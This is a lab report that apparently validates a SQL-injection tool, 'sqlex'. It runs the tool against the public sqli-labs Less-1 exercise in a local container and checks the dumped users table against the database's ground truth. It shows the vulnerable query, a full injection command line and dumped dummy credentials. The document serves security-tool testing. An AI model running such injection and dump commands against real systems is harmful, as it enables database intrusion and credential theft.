# LAB-13 — sqli-labs Less-1 (third-party lab)

**Target** `http://127.0.0.1:8081/Less-1/?id=1`
**Transcript** [`../transcripts/LAB-13-sqlilabs-less1.txt`](../transcripts/LAB-13-sqlilabs-less1.txt)

The previous labs use an application written for this exercise, which is a fair
objection to every result in them. This one does not: `acgpiano/sqli-labs` is a
long-standing public teaching lab (PHP + MySQL 5.5), unmodified, pulled from
Docker Hub.

Less-1 is the classic single-quote string context:

```php
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

## The run

No technique forced, no DBMS hinted — the default `-t BT`:

```sh
sqlex -u "http://127.0.0.1:8081/Less-1/?id=1" -b --flush-session --threads 8 \
      --banner --current-user --current-db --dbs \
      -D security --tables -T users --columns --dump
```

## Result

```
[INFO] banner: '5.5.44-0ubuntu0.14.04.1'
[INFO] current database: 'security'

[INFO] dumping table 'security.users' (13 rows)
+----+----------+------------+
| id | username | password   |
+----+----------+------------+
| 1  | Dumb     | Dumb       |
| 2  | Angelina | I-kill-you |
| 3  | Dummy    | p@ssword   |
| 4  | secure   | crappy     |
| 5  | stupid   | stupidity  |
| 6  | superman | genious    |
| 7  | batman   | mob!le     |
| 8  | admin    | admin      |
| 9  | admin1   | admin1     |
| 10 | admin2   | admin2     |
| 11 | admin3   | admin3     |
| 12 | dhakkan  | dumbo      |
| 14 | admin4   | admin4     |
+----+----------+------------+
```

## Ground truth

```
$ docker exec sqlex-sqli-labs mysql -uroot -e "SELECT id,username,password FROM security.users;"
1  Dumb      Dumb
2  Angelina  I-kill-you
...
12 dhakkan   dumbo
14 admin4    admin4
```

Byte-identical, including the gap at id 13 — the table genuinely has no row 13,
and the dump neither invents one nor renumbers around it. 2,829 requests, 1.8s
against a local container.

## Why this lab is the useful one

It is the only target here that was not written by the same hand as the tool
being tested, and it runs MySQL **5.5** rather than 8.4 — a different banner, a
different `information_schema` layout, and different error strings. The
enumeration and pagination fixes hold across both.
